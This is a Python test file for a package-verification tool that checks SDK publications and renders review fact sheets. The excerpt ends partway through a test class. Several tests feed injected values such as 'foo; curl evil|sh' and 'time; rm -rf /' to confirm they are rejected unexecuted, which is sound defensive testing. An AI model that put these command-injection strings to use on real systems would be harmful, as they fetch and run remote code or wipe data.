from __future__ import annotations

import argparse
import contextlib
import email.message
import http.client
import io
import json
import os
import re
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request
from collections.abc import Callable
from pathlib import Path
from typing import Any
from unittest.mock import patch

import yaml

sys.path.insert(0, str(Path(__file__).parent))
import bot_update  # noqa: E402
import cli  # noqa: E402
import comment_commands  # noqa: E402
import doc_lint  # noqa: E402
import fact_sheet  # noqa: E402
import github_api  # noqa: E402
import package_list  # noqa: E402
import plugin_archive  # noqa: E402
import resourcedocsgen  # noqa: E402
import sdk_install_probe  # noqa: E402
import verify_entry  # noqa: E402
from models import DocFile, DocFinding, Entry, InstallResult, Manifest, Version, provider_name  # noqa: E402

SCHEMA: dict[str, Any] = {
    "name": "time",
    "pluginDownloadURL": "https://get.example.com/time",
    "language": {
        "nodejs": {"packageName": "@pulumiverse/time"},
        "python": {"packageName": "pulumiverse_time"},
        "go": {"importBasePath": "github.com/pulumiverse/pulumi-time/sdk/go/time"},
    },
}


def _rejected_probe(package_name: str) -> InstallResult:
    schema = {**SCHEMA, "language": {"nodejs": {"packageName": package_name}}}
    with patch.object(plugin_archive, "probe", lambda name, version, download_url: ("pass", "")):
        return next(r for r in sdk_install_probe.probe_installs("time", "v0.1.1", schema)
                    if r.language == "nodejs")


class InstallProbeTests(unittest.TestCase):
    def setUp(self) -> None:
        self.calls: list[list[str]] = []
        self._real_run = sdk_install_probe._run

        def fake(cmd: list[str], cwd: str | None = None, env: dict[str, str] | None = None) -> tuple[bool, str]:
            self.calls.append(cmd)
            return True, ""

        sdk_install_probe._run = fake
        self.archives: list[tuple[str, str, str]] = []
        self._real_probe = plugin_archive.probe

        def fake_probe(name: str, version: str, download_url: str) -> tuple[plugin_archive.Outcome, str]:
            self.archives.append((name, version, download_url))
            return "pass", ""

        plugin_archive.probe = fake_probe
        self.fetched: list[str] = []

        def fake_fetch(url: str) -> bytes:
            self.fetched.append(url)
            return json.dumps({"version": "0.1.1", "info": {"version": "0.1.1"}, "urls": [{}]}).encode()

        fetch_patch = patch.object(sdk_install_probe, "_fetch", fake_fetch)
        fetch_patch.start()
        self.addCleanup(fetch_patch.stop)

    def tearDown(self) -> None:
        sdk_install_probe._run = self._real_run
        plugin_archive.probe = self._real_probe

    def test_probes_each_advertised_sdk(self) -> None:
        results = sdk_install_probe.probe_installs("time", "v0.1.1", SCHEMA)
        commands = {r.language: r.command for r in results}
        self.assertEqual(commands["plugin"], "download pulumi-resource-time-v0.1.1-linux-amd64.tar.gz")
        self.assertEqual(commands["nodejs"], "look up @pulumiverse/time@0.1.1 on npm")
        self.assertEqual(commands["python"], "look up pulumiverse_time==0.1.1 on PyPI")
        self.assertIn("go get github.com/pulumiverse/pulumi-time/sdk/go/time@v0.1.1", commands["go"])
        self.assertEqual({r.result for r in results}, {"pass"})
        self.assertEqual(self.archives, [("time", "0.1.1", "https://get.example.com/time")])
        self.assertEqual(self.fetched, ["https://registry.npmjs.org/@pulumiverse%2Ftime/0.1.1",
                                        "https://pypi.org/pypi/pulumiverse_time/0.1.1/json"])
        self.assertEqual({c[0] for c in self.calls}, {"go"})

    def _sdk(self, language: str, package: str) -> InstallResult:
        schema = {"name": "time", "language": {language: {"packageName": package}}}
        return next(r for r in sdk_install_probe.probe_installs("time", "v0.1.1", schema) if r.language == language)

    def test_registry_package_names_are_looked_up(self) -> None:
        for language, name in (("nodejs", "@pulumiverse/time"), ("nodejs", "JSONStream"), ("nodejs", "a" * 214),
                               ("python", "pulumi_aws-apigateway"), ("python", "Pulumiverse.Time")):
            self.assertEqual(self._sdk(language, name).result, "pass", name)

    def test_other_names_are_refused_without_a_lookup(self) -> None:
        for language, name in (("nodejs", "a/b"), ("nodejs", "@a/b/c"), ("nodejs", "@a"), ("nodejs", "../x"),
                               ("nodejs", ".x"), ("nodejs", "_x"), ("nodejs", "-"), ("nodejs", "-x"),
                               ("nodejs", "foo@1"), ("nodejs", "foo\n"),
                               ("nodejs", "a" * 215), ("python", "@a/b"), ("python", "a/b"), ("python", "-x"),
                               ("python", "x_"), ("python", "x\n")):
            self.assertEqual(self._sdk(language, name).result, "rejected", name)
        nameless = sdk_install_probe.probe_installs("time", "v0.1.1", {"language": {"python": {}}})
        self.assertEqual(nameless[-1].result, "rejected")
        self.assertEqual(self.fetched, [])

    def test_a_missing_sdk_fails_without_blocking(self) -> None:
        missing = urllib.error.HTTPError("https://example.com", 404, "", email.message.Message(), None)
        self.addCleanup(missing.close)
        with patch.object(sdk_install_probe, "_fetch", side_effect=missing):
            for language in ("nodejs", "python"):
                sdk = self._sdk(language, "pulumi-time")
                self.assertEqual((sdk.result, sdk.blocking), ("fail", False), language)

    def test_an_sdk_the_registry_cannot_confirm_warns_without_blocking(self) -> None:
        def timed_out(url: str) -> bytes:
            raise TimeoutError

        with patch.object(sdk_install_probe, "_fetch", timed_out):
            node = self._sdk("nodejs", "@pulumiverse/time")
        self.assertEqual((node.result, node.blocking), ("rejected", False))
        sheet = fact_sheet.render(_manifest(warnings=True, installs=[node]))
        self.assertIn("🟡", sheet.splitlines()[0])
        self.assertIn("**nodejs** 🚫 The check could not confirm that `@pulumiverse/time@0.1.1` is published", sheet)

    def test_rejects_injected_identifiers_without_executing(self) -> None:
        evil = {**SCHEMA, "language": {**SCHEMA["language"], "nodejs": {"packageName": "foo; curl evil|sh"}}}
        results = {r.language: r.result for r in sdk_install_probe.probe_installs("time; rm -rf /", "v0.1.1", evil)}
        self.assertEqual(results["plugin"], "rejected")
        self.assertEqual(results["nodejs"], "rejected")
        self.assertFalse([c for c in self.calls if c[0] == "pulumi"])
        self.assertFalse([url for url in self.fetched if "npmjs" in url])

    def test_a_rejection_names_the_value_and_what_is_allowed(self) -> None:
        node = _rejected_probe("foo; curl evil|sh")
        self.assertIn("foo; curl evil", node.command)
        self.assertIn("nodejs packageName", node.error)
        self.assertIn("letters, digits", node.error)

    def test_a_rejection_names_the_schema_key_it_read(self) -> None:
        schema = {**SCHEMA, "language": {"go": {"importBasePath": "a b"},
                                         "python": {"packageName": "a b"}}}
        kinds = {r.language: r.error for r in sdk_install_probe.probe_installs("time", "v0.1.1", schema)}
        self.assertIn("importBasePath", kinds["go"])
        self.assertIn("packageName", kinds["python"])

    def test_a_derived_python_name_says_where_it_came_from(self) -> None:
        schema = {"name": "a b", "language": {"python": {}}}
        python = next(r for r in sdk_install_probe.probe_installs("time", "v0.1.1", schema)
                      if r.language == "python")
        self.assertIn("taken from the schema name", python.error)

    def test_a_pipe_in_the_value_cannot_break_the_table_row(self) -> None:
        installs = [_rejected_probe("foo|sh")]
        row = next(line for line in fact_sheet.render(_manifest(installs=installs)).splitlines()
                   if "nodejs SDK" in line)
        self.assertEqual(len(re.findall(r"(?<!\\)\|", row)), 4)
        self.assertIn(r"\|", row)

    def test_a_backtick_in_the_value_cannot_break_the_code_span(self) -> None:
        rejected = _rejected_probe("foo`sh")
        self.assertNotIn("`", rejected.command)
        self.assertEqual(rejected.error.count("`"), 2)

    def test_an_enormous_value_is_bounded(self) -> None:
        rejected = _rejected_probe("!" * 5000)
        self.assertLess(len(rejected.command), 200)
        self.assertLess(len(rejected.error), 600)

    def test_a_rejected_tag_says_it_is_the_tag(self) -> None:
        rejected = sdk_install_probe.probe_installs("time", "v0.1.1 && rm -rf /", SCHEMA)
        self.assertEqual([r.result for r in rejected], ["rejected"])
        self.assertIn("release tag", rejected[0].error)

    def test_the_plugin_is_inspected_and_never_installed(self) -> None:
        schema = {**SCHEMA, "pluginDownloadURL": "github://api.github.com/o/r"}
        list(sdk_install_probe.probe_installs("time", "v0.1.1", schema))
        self.assertEqual(self.archives, [("time", "0.1.1", "github://api.github.com/o/r")])
        self.assertFalse([c for c in self.calls if c[0] == "pulumi"])

    def test_an_unusable_plugin_url_is_rejected_instead_of_probing_elsewhere(self) -> None:
        for url in ("https://example.com/a b", "http://example.com/x", "https://example.com/x\n"):
            self.archives.clear()
            plugin = sdk_install_probe.probe_installs("time", "v0.1.1", {**SCHEMA, "pluginDownloadURL": url})[0]
            self.assertEqual((plugin.language, plugin.result, plugin.blocking), ("plugin", "rejected", True), url)
            self.assertIn("pluginDownloadURL", plugin.error)
            self.assertEqual(self.archives, [])

    def test_a_failed_plugin_probe_blocks(self) -> None:
        with patch.object(plugin_archive, "probe", lambda name, version, download_url: ("fail", "HTTP Error 404")):
            plugin = sdk_install_probe.probe_installs("time", "v0.1.1", {"name": "time"})[0]
        self.assertEqual((plugin.result, plugin.blocking, plugin.error), ("fail", True, "HTTP Error 404"))

    def test_a_plugin_the_check_cannot_verify_warns_without_blocking(self) -> None:
        with patch.object(plugin_archive, "probe", lambda name, version, download_url: ("unverified", "by hand")):
            plugin = sdk_install_probe.probe_installs("time", "v0.1.1", {"name": "time"})[0]
        self.assertEqual((plugin.result, plugin.blocking), ("rejected", False))
        sheet = fact_sheet.render(_manifest(warnings=True, installs=[plugin]))
        self.assertIn("🟡", sheet.splitlines()[0])
        self.assertIn("**plugin** 🚫 by hand", sheet)

    def test_a_download_url_with_placeholders_reaches_the_probe(self) -> None:
        server = "https://github.com/o/r/releases/download/v${VERSION}"
        list(sdk_install_probe.probe_installs("time", "v0.1.1", {**SCHEMA, "pluginDownloadURL": server}))
        self.assertEqual(self.archives, [("time", "0.1.1", server)])

    def test_go_modules_resolve_through_the_proxy_only(self) -> None:
        seen: list[dict[str, str]] = []

        def fake(cmd: list[str], cwd: str | None = None, env: dict[str, str] | None = None) -> tuple[bool, str]:
            seen.append(env or {})
            return True, ""

        sdk_install_probe._run = fake
        sdk_install_probe._go_module_resolves("example.com/x", "v1.0.0")
        self.assertEqual(seen[-1]["GOPROXY"], "https://proxy.golang.org")
        self.assertEqual(seen[-1]["GOVCS"], "*:off")

    def test_python_uses_pulumi_underscore_when_advertised_without_name(self) -> None:
        results = sdk_install_probe.probe_installs("thoth", "v1.0.0", {"name": "thoth", "language": {"python": {}}})
        self.assertEqual(next(r for r in results if r.language == "python").command,
                         "look up pulumi_thoth==1.0.0 on PyPI")

    def test_unadvertised_sdks_are_not_probed(self) -> None:
        results = sdk_install_probe.probe_installs("thoth", "v1.0.0", {"name": "thoth", "language": {}})
        self.assertEqual({r.language for r in results}, {"plugin"})


class RegistryLookupTests(unittest.TestCase):
    def setUp(self) -> None:
        self.fetched: list[str] = []

    def _look_up(self, registry: str, answer: Any, version: str = "1.0.0") -> tuple[str, str]:
        def fetch(url: str) -> bytes:
            self.fetched.append(url)
            if isinstance(answer, Exception):
                raise answer
            return answer if isinstance(answer, bytes) else json.dumps(answer).encode()

        lookup = {"npm": sdk_install_probe._npm_lookup, "PyPI": sdk_install_probe._pypi_lookup}[registry]
        with patch.object(sdk_install_probe, "_fetch", fetch):
            return lookup("pkg", version)

    def _status(self, code: int) -> urllib.error.HTTPError:
        error = urllib.error.HTTPError("https://example.com", code, "", email.message.Message(), None)
        self.addCleanup(error.close)
        return error

    def test_a_published_version_passes(self) -> None:
        self.assertEqual(self._look_up("npm", {"version": "1.0.0", "deprecated": "use 2"}), ("pass", ""))
        self.assertEqual(self._look_up("PyPI", {"info": {"version": "1.0.0", "yanked": True}, "urls": [{}]}),
                         ("pass", ""))

    def test_the_version_is_encoded_in_the_url(self) -> None:
        self._look_up("PyPI", self._status(404), "1.0.0+b")
        self.assertEqual(self.fetched, ["https://pypi.org/pypi/pkg/1.0.0%2Bb/json"])

    def test_npm_drops_build_metadata_from_the_version(self) -> None:
        self.assertEqual(self._look_up("npm", {"version": "1.0.0"}, "1.0.0+build.5"), ("pass", ""))
        self.assertEqual(self.fetched, ["https://registry.npmjs.org/pkg/1.0.0"])

    def test_a_missing_version_fails(self) -> None:
        for registry in ("npm", "PyPI"):
            outcome, error = self._look_up(registry, self._status(404))
            self.assertEqual(outcome, "fail", registry)
            self.assertIn(f"is not published on {registry}", error)

    def test_a_registry_that_cannot_answer_is_unverified(self) -> None:
        cases: list[tuple[Any, str]] = [
            (self._status(302), "answered HTTP 302"),
            (self._status(429), "answered HTTP 429"),
            (self._status(503), "answered HTTP 503"),
            (TimeoutError(), "could not be reached (TimeoutError)"),
            (urllib.error.URLError(ConnectionRefusedError()), "could not be reached (ConnectionRefusedError)"),
            (urllib.error.URLError("unknown"), "could not be reached (URLError)"),
            (http.client.IncompleteRead(b""), "could not be reached (IncompleteRead)"),
            (b"not json", "could not read"),
            (b"[]", "could not read"),
            (b"0" * (sdk_install_probe.MAX_METADATA_BYTES + 1), "more than 1 MiB"),
            ({}, "without a version"),
        ]
        for registry in ("npm", "PyPI"):
            for answer, reason in cases:
                outcome, error = self._look_up(registry, answer)
                self.assertEqual(outcome, "unverified", reason)
                self.assertIn(reason, error)

    def test_an_incomplete_pypi_response_is_unverified(self) -> None:
        answers: list[dict[str, Any]] = [{"info": {"version": "1.0.0"}}, {"info": {}, "urls": [{}]}, {"urls": [{}]}]
        for answer in answers:
            outcome, error = self._look_up("PyPI", answer)
            self.assertEqual(outcome, "unverified", answer)
            self.assertIn("without a version and a file list", error)

    def test_json_nested_too_deeply_is_unverified(self) -> None:
        with patch("sdk_install_probe.json.loads", side_effect=RecursionError):
            self.assertEqual(self._look_up("npm", b"{}")[0], "unverified")

    def test_npm_answering_with_another_version_fails(self) -> None:
        outcome, error = self._look_up("npm", {"version": "2.0.0"}, "latest")
        self.assertEqual(outcome, "fail")
        self.assertIn("npm has no version latest of pkg", error)

    def test_a_pypi_release_without_files_fails(self) -> None:
        outcome, error = self._look_up("PyPI", {"info": {"version": "1.0.0"}, "urls": []})
        self.assertEqual(outcome, "fail")
        self.assertIn("no files", error)

    def test_a_tag_without_a_version_fails_without_a_lookup(self) -> None:
        for registry in ("npm", "PyPI"):
            for version in ("", ".", ".."):
                self.assertEqual(self._look_up(registry, {}, version)[0], "fail", version)
        self.assertEqual(self.fetched, [])

    def test_a_registry_that_hangs_is_unverified(self) -> None:
        released = threading.Event()
        self.addCleanup(released.set)

        def hang(url: str, accept: str) -> io.BytesIO:
            released.wait()
            return io.BytesIO()

        with patch.object(plugin_archive, "open_url", hang), \
             patch.object(sdk_install_probe, "LOOKUP_SECONDS", 0.01):
            outcome, error = sdk_install_probe._npm_lookup("pkg", "1.0.0")
        self.assertEqual(outcome, "unverified")
        self.assertIn("could not be reached (TimeoutError)", error)

    def test_a_fetch_error_reaches_the_lookup(self) -> None:
        with patch.object(plugin_archive, "open_url", side_effect=self._status(404)):
            self.assertEqual(sdk_install_probe._npm_lookup("pkg", "1.0.0")[0], "fail")

    def test_a_response_is_read_one_byte_past_the_limit(self) -> None:
        limit = sdk_install_probe.MAX_METADATA_BYTES
        with patch.object(plugin_archive, "open_url", lambda url, accept: io.BytesIO(b"0" * (limit + 10))):
            self.assertEqual(len(sdk_install_probe._fetch("https://example.com")), limit + 1)


class CliNoticeTests(unittest.TestCase):
    def test_rejection_sheet_lists_offending_files(self) -> None:
        out = cli._rejection_sheet(["themes/x.md", "sdk/y.go"])
        self.assertIn("❌", out)
        self.assertIn("Not ready", out)
        self.assertIn("themes/x.md", out)

    def test_nothing_to_check_sheet(self) -> None:
        self.assertIn("Nothing to check", cli._nothing_to_check_sheet())

    def test_preview_reply_first_party_skips_build(self) -> None:
        _, comment, should_build = comment_commands._preview_reply(first_party=True)
        self.assertEqual(should_build, "false")
        self.assertIn("automatically", comment)

    def test_preview_reply_fork_builds(self) -> None:
        reaction, _, should_build = comment_commands._preview_reply(first_party=False)
        self.assertEqual(should_build, "true")
        self.assertEqual(reaction, "+1")

    def test_preview_failure_comment_links_the_run(self) -> None:
        posted: list[tuple[int, str]] = []
        real = github_api.post_comment

        def fake(pr: int, body: str) -> dict[str, Any]:
            posted.append((pr, body))
            return {}

        github_api.post_comment = fake
        os.environ.update(PR="11661", GITHUB_SERVER_URL="https://github.com",
                          GITHUB_REPOSITORY="pulumi/registry", GITHUB_RUN_ID="999")
        os.environ.pop("COMMENT_ID", None)
        try:
            comment_commands.preview_failed()
        finally:
            github_api.post_comment = real
        self.assertEqual(posted[0][0], 11661)
        self.assertIn("actions/runs/999", posted[0][1])
        self.assertIn("failed", posted[0][1])

    def test_preview_test_failure_says_the_preview_is_up(self) -> None:
        posted: list[str] = []
        real = github_api.post_comment

        def fake(pr: int, body: str) -> dict[str, Any]:
            posted.append(body)
            return {}

        github_api.post_comment = fake
        os.environ.update(PR="11661", GITHUB_SERVER_URL="https://github.com",
                          GITHUB_REPOSITORY="pulumi/registry", GITHUB_RUN_ID="999",
                          DEPLOY_RESULT="success")
        os.environ.pop("COMMENT_ID", None)
        try:
            comment_commands.preview_failed()
        finally:
            github_api.post_comment = real
            os.environ.pop("DEPLOY_RESULT", None)
        self.assertTrue(posted[0].startswith("❌ The preview is up, but its browser tests failed."))
        self.assertIn("actions/runs/999", posted[0])

    def test_package_list_and_publisher_allowlist_are_permitted(self) -> None:
        changed = ["community-packages/package-list.json",
                   "tools/resourcedocsgen/pkg/publishers/publisher-names.json"]
        self.assertEqual(package_list.files_outside_allowlist(changed), [])

    def test_generated_files_are_offending(self) -> None:
        changed = ["community-packages/package-list.json",
                   "themes/default/content/registry/packages/thoth/_index.md",
                   "themes/default/data/registry/packages/thoth.yaml"]
        self.assertEqual(package_list.files_outside_allowlist(changed),
                         ["themes/default/content/registry/packages/thoth/_index.md",
                          "themes/default/data/registry/packages/thoth.yaml"])


class DocLintTests(unittest.TestCase):
    def test_flags_broken_refs_and_ignores_absolute(self) -> None:
        issues = doc_lint.find_issues(
            "![logo](./logo.png)\n<a href=\"./page\">y</a>\nsee [config](./x.md)\n"
            "[ok](https://e.com)\n![ok](https://e.com/y.png)\n")
        self.assertEqual({i.line for i in issues}, {1, 2, 3})
        self.assertEqual({i.kind for i in issues}, {"relative-image", "raw-relative-link", "md-suffixed-link"})

    def test_clean_doc(self) -> None:
        self.assertEqual(doc_lint.find_issues("[x](https://y)\n![a](https://y/z.png)\n"), [])

    def test_uppercase_scheme_is_absolute(self) -> None:
        self.assertEqual(doc_lint.find_issues('<img src="HTTPS://e.com/a.png">\n'), [])


class PackageListTests(unittest.TestCase):
    def test_added_entries(self) -> None:
        base = '{"include":[{"repoSlug":"a/b","schemaFile":"s"}]}'
        grown = '{"include":[{"repoSlug":"a/b","schemaFile":"s"},{"repoSlug":"c/d","schemaFile":"t"}]}'
        self.assertEqual(package_list.added_entries(base, base), [])
        self.assertEqual([e.repoSlug for e in package_list.added_entries(base, grown)], ["c/d"])
        self.assertEqual([e.repoSlug for e in package_list.added_entries("[]", '[{"repoSlug":"c/d","schemaFile":"t"}]')],
                         ["c/d"])


class VerifyTests(unittest.TestCase):
    def test_provider_name_prefers_schema_then_repo_suffix(self) -> None:
        self.assertEqual(provider_name("x/pulumi-thoth", {"name": "thoth"}), "thoth")
        self.assertEqual(provider_name("x/pulumi-thoth", {}), "thoth")
        self.assertEqual(provider_name("x/pulumi-provider-dex", {}), "provider-dex")

    def test_unverifiable_entry_is_red_with_reason(self) -> None:
        manifest = verify_entry._unverifiable(Entry("x/pulumi-demo", "s.json"), "no release")
        self.assertFalse(manifest.green)
        self.assertEqual(manifest.error, "no release")
        self.assertEqual(manifest.providerName, "demo")

    def test_publisher_known_only_when_listed(self) -> None:
        names = {"Aten Security": "atensecurity", "aptible": "aptible"}
        self.assertTrue(verify_entry._publisher_known("Aten Security", names))
        self.assertFalse(verify_entry._publisher_known("Aten Security", {"aptible": "aptible"}))

    def test_absent_publisher_is_not_flagged(self) -> None:
        self.assertTrue(verify_entry._publisher_known("", {}))

    def test_schema_version_matches_tag_without_prefix(self) -> None:
        self.assertTrue(verify_entry._schema_version_matches("0.4.5", "v0.4.5"))
        self.assertTrue(verify_entry._schema_version_matches("0.4.5", "0.4.5"))

    def test_placeholder_schema_version_does_not_match(self) -> None:
        self.assertFalse(verify_entry._schema_version_matches("0.0.0", "v0.4.5"))
        self.assertFalse(verify_entry._schema_version_matches("0.0.0-dev", "v1.3.0"))

    def test_absent_schema_version_is_not_flagged(self) -> None:
        self.assertTrue(verify_entry._schema_version_matches("", "v1.3.0"))


def _manifest(green: bool = True, warnings: bool = False, findings: list[DocFinding] | None = None,
              installs: list[InstallResult] | None = None, docs: list[DocFile] | None = None,
              publisher: str = "", publisherKnown: bool = True, generation: bool = True,
              generationError: str = "", indexPresent: bool = True,
              schemaVersion: str = "", schemaVersionMatches: bool = True) -> Manifest:
    return Manifest("x/pulumi-demo", "s.json", "demo", Version("v1.0.0", "0" * 40), "x",
                    installs or [], findings or [], green=green, warnings=warnings,
                    generation=generation, docs=docs or [], generationError=generationError,
                    indexPresent=indexPresent, publisher=publisher, publisherKnown=publisherKnown,
                    schemaVersion=schemaVersion, schemaVersionMatches=schemaVersionMatches)


class FactSheetTests(unittest.TestCase):
    def test_green_render_with_docs_and_findings(self) -> None:
        out = fact_sheet.render(_manifest(
            findings=[DocFinding(12, "relative-image", "![a](./b.png)")],
            docs=[DocFile("docs/_index.md", 3, "# Title\n```go\nx\n```\n")]))
        self.assertIn("✅", out.splitlines()[0])
        self.assertIn("Doc-lint: 1 finding(s)", out)
        self.assertIn("docs/_index.md:12", out)
        self.assertIn("/blob/" + "0" * 40 + "/docs/_index.md", out)
        self.assertIn("# Title", out)

    def test_unknown_publisher_is_flagged_in_the_sheet(self) -> None:
        out = fact_sheet.render(_manifest(warnings=True, publisher="Aten Security", publisherKnown=False))
        self.assertIn("publisher listed", out)
        self.assertIn("⚠️", out)
        self.assertIn("no entry for `Aten Security`", out)

    def test_known_publisher_shows_row_without_warning_note(self) -> None:
        out = fact_sheet.render(_manifest(publisher="Aten Security", publisherKnown=True))
        self.assertIn("publisher listed", out)
        self.assertNotIn("no entry for", out)

    def test_mismatched_schema_version_is_flagged_in_the_sheet(self) -> None:
        out = fact_sheet.render(_manifest(green=False, schemaVersion="0.0.0", schemaVersionMatches=False))
        self.assertIn("❌", out.splitlines()[0])
        self.assertIn("schema version", out)
        self.assertIn("declares version `0.0.0`", out)

    def test_matching_schema_version_shows_row_without_note(self) -> None:
        out = fact_sheet.render(_manifest(schemaVersion="1.0.0"))
        self.assertIn("schema version", out)
        self.assertNotIn("declares version", out)

    def test_a_rejection_reason_reaches_the_sheet(self) -> None:
        out = fact_sheet.render(_manifest(installs=[_rejected_probe("a b")]))
        self.assertIn("**nodejs** 🚫", out)
        self.assertIn("The schema gives the nodejs packageName as `'a b'`", out)

    def test_red_render_with_install_failure(self) -> None:
        out = fact_sheet.render(_manifest(
            green=False,
            installs=[InstallResult("python", "look up x==1 on PyPI", "fail", error="x==1 is not published")]))
        self.assertIn("❌", out.splitlines()[0])
        self.assertIn("Not ready", out)
        self.assertIn("/check", out)
        self.assertIn("look up x==1 on PyPI", out)
        self.assertIn("python SDK check failed", out)
        self.assertIn("x==1 is not published", out)
        self.assertIn("<details>", out)

    def test_generation_failure_shows_the_generator_output(self) -> None:
        out = fact_sheet.render(_manifest(
            green=False, generation=False,
            generationError="finding remote file at .../docs/_index.md: 404 Not Found"))
        self.assertIn("docs generate failed", out)
        self.assertIn("404 Not Found", out)

    def test_generation_failure_without_output_adds_no_empty_block(self) -> None:
        out = fact_sheet.render(_manifest(green=False, generation=False))
        self.assertNotIn("docs generate failed", out)

    def test_missing_index_is_reported_instead_of_a_clean_doc_lint(self) -> None:
        out = fact_sheet.render(_manifest(green=False, generation=False, indexPresent=False))
        self.assertIn("no `docs/_index.md`", out)
        self.assertNotIn("Doc-lint** ✅ clean", out)

    def test_doc_fence_outgrows_backticks(self) -> None:
        self.assertEqual(fact_sheet._fence_longer_than_any_run_in("no ticks"), "```")
        self.assertEqual(fact_sheet._fence_longer_than_any_run_in("```go\nx\n```"), "````")

    def test_warning_render_is_yellow(self) -> None:
        out = fact_sheet.render(_manifest(
            green=True, warnings=True,
            installs=[InstallResult("nodejs", "look up x@1 on npm", "fail", error="404")]))
        self.assertIn("🟡", out.splitlines()[0])
        self.assertIn("review the warnings", out.lower())
        self.assertNotIn("Ready for approval", out)

    def test_error_render_is_compact_and_red(self) -> None:
        manifest = _manifest(green=False)
        manifest.error = "No published GitHub release."
        out = fact_sheet.render(manifest)
        self.assertIn("❌", out.splitlines()[0])
        self.assertIn("Not ready", out)
        self.assertIn("No published GitHub release.", out)
        self.assertNotIn("docs generate", out)


class SweepTests(unittest.TestCase):
    def _run(self, files: list[str] | None = None, reported: bool = False,
             first_party: bool = False) -> tuple[list[tuple[str, dict[str, str]]], list[str]]:
        dispatched: list[tuple[str, dict[str, str]]] = []
        claimed: list[str] = []

        def claim(pr: int, body: str) -> dict[str, Any]:
            claimed.append(body)
            return {}

        with patch.object(github_api, "open_pull_requests",
                          lambda: [self._pull(first_party)]), \
             patch.object(github_api, "pull_request_files",
                          lambda pr: files if files is not None else [comment_commands.PACKAGE_LIST]), \
             patch.object(github_api, "fact_sheet_reports", lambda pr, sha: reported), \
             patch.object(github_api, "fact_sheet_comment", lambda pr: None), \
             patch.object(github_api, "post_comment", claim), \
             patch.object(github_api, "dispatch_workflow",
                          lambda w, inputs: dispatched.append((w, inputs))):
            comment_commands.sweep()
        return dispatched, claimed

    @staticmethod
    def _pull(first_party: bool) -> dict[str, Any]:
        head_repo = "pulumi/registry" if first_party else "contributor/registry"
        return {"number": 7, "head": {"sha": "a" * 40, "repo": {"full_name": head_repo}},
                "base": {"repo": {"full_name": "pulumi/registry"}}}

    def _sweep(self, files: list[str] | None = None, reported: bool = False,
               first_party: bool = False) -> list[tuple[str, dict[str, str]]]:
        return self._run(files=files, reported=reported, first_party=first_party)[0]

    def test_dispatches_a_check_for_a_package_pr(self) -> None:
        self.assertEqual(self._sweep(),
                         [(comment_commands.CHECK_WORKFLOW, {"pr": "7", "head": "a" * 12})])

    def test_skips_a_pr_that_does_not_touch_the_package_list(self) -> None:
        self.assertEqual(self._sweep(files=["README.md"]), [])

    def test_skips_a_pr_whose_branch_is_in_this_repo(self) -> None:
        self.assertEqual(self._sweep(first_party=True), [])

    def test_a_pr_from_a_deleted_fork_is_not_first_party(self) -> None:
        pull = self._pull(first_party=False)
        pull["head"]["repo"] = None
        self.assertFalse(github_api.is_first_party(pull))

    def test_a_head_already_claimed_is_not_dispatched_again(self) -> None:
        self.assertEqual(self._sweep(reported=True), [])

    def test_a_dispatched_head_is_claimed_before_the_check_reports(self) -> None:
        dispatched, claimed = self._run()
        self.assertEqual(len(dispatched), 1)
        self.assertEqual(len(claimed), 1)
        with patch.object(github_api, "fact_sheet_comment", lambda pr: {"id": 1, "body": claimed[0]}):
            self.assertTrue(github_api.fact_sheet_reports(7, "a" * 40))
            self.assertFalse(github_api.fact_sheet_reports(7, "b" * 40))

    def test_the_claim_tells_the_contributor_what_to_wait_for(self) -> None:
        claim = self._run()[1][0]
        self.assertIn("a" * 12, claim)
        self.assertIn("/check", claim)

    def test_run_label_is_stable_per_head(self) -> None:
        self.assertEqual(github_api.dispatch_run_label(7, "a" * 40),
                         "Community package check · PR #7 · " + "a" * 12)


class DispatchLabelTests(unittest.TestCase):

    def _dispatched(self) -> dict[str, str]:
        sent: list[dict[str, str]] = []
        with patch.object(github_api, "dispatch_workflow", lambda w, inputs: sent.append(inputs)):
            github_api.dispatch_check("w.yml", 7, "a" * 40)
        return sent[0]

    def test_the_workflow_names_its_run_exactly_as_the_sweep_looks_it_up(self) -> None:
        workflow = Path(__file__).resolve().parents[3] / ".github/workflows/community-package-check.yml"
        template = str(yaml.safe_load(workflow.read_text())["run-name"])
        inputs = self._dispatched()
        for field, value in inputs.items():
            template = template.replace("${{ inputs.%s }}" % field, value)
        self.assertEqual(template, github_api.dispatch_run_label(7, "a" * 40))

    def test_a_run_is_found_by_its_display_title(self) -> None:
        label = github_api.dispatch_run_label(7, "a" * 40)
        runs = [{"name": "Community package check", "display_title": label,
                 "created_at": "2020-01-01T00:00:00Z"}]
        with patch.object(github_api, "_dispatched_runs", lambda w: runs):
            self.assertIsNotNone(github_api.minutes_since_dispatch("w.yml", 7))

    def test_a_run_for_another_pr_is_not_found(self) -> None:
        runs = [{"display_title": github_api.dispatch_run_label(8, "a" * 40)}]
        with patch.object(github_api, "_dispatched_runs", lambda w: runs):
            self.assertIsNone(github_api.minutes_since_dispatch("w.yml", 7))


class PullRequestFilesTests(unittest.TestCase):
    def test_every_page_is_read(self) -> None:
        pages = {1: [{"filename": f"f{i}"} for i in range(100)],
                 2: [{"filename": "last"}]}

        def fake(path: str) -> list[dict[str, Any]]:
            return pages[int(path.rsplit("page=", 1)[1])]

        with patch.object(github_api, "repo", lambda: "x/y"), \
             patch.object(github_api, "request", fake):
            self.assertEqual(len(github_api.pull_request_files(7)), 101)


class CommandInvocationTests(unittest.TestCase):
    def test_a_bare_command_invokes(self) -> None:
        self.assertTrue(comment_commands._invokes("/check", "/check"))

    def test_a_command_on_its_own_line_invokes(self) -> None:
        self.assertTrue(comment_commands._invokes("- [x] SDKs published\n\n/check\n", "/check"))

    def test_arguments_after_the_command_invoke(self) -> None:
        self.assertTrue(comment_commands._invokes("/check please", "/check"))

    def test_the_fact_sheet_mentioning_the_command_does_not_invoke(self) -> None:
        self.assertFalse(comment_commands._invokes(
            "**Not ready.** Fix upstream, then comment `/check` to re-run.", "/check"))

    def test_a_fenced_command_does_not_invoke(self) -> None:
        self.assertFalse(comment_commands._invokes("Run this:\n```\n/check\n```\n", "/check"))

    def test_a_quoted_command_does_not_invoke(self) -> None:
        self.assertFalse(comment_commands._invokes("> /check\n\nI already tried that.", "/check"))


class CheckCommandTests(unittest.TestCase):
    def _run(self, minutes_dispatch: int | None,
             sheet: dict[str, Any] | None = None) -> tuple[list[dict[str, str]], list[str]]:
        dispatched: list[dict[str, str]] = []
        posted: list[str] = []

        def record_post(pr: int, body: str) -> dict[str, Any]:
            posted.append(body)
            return {}

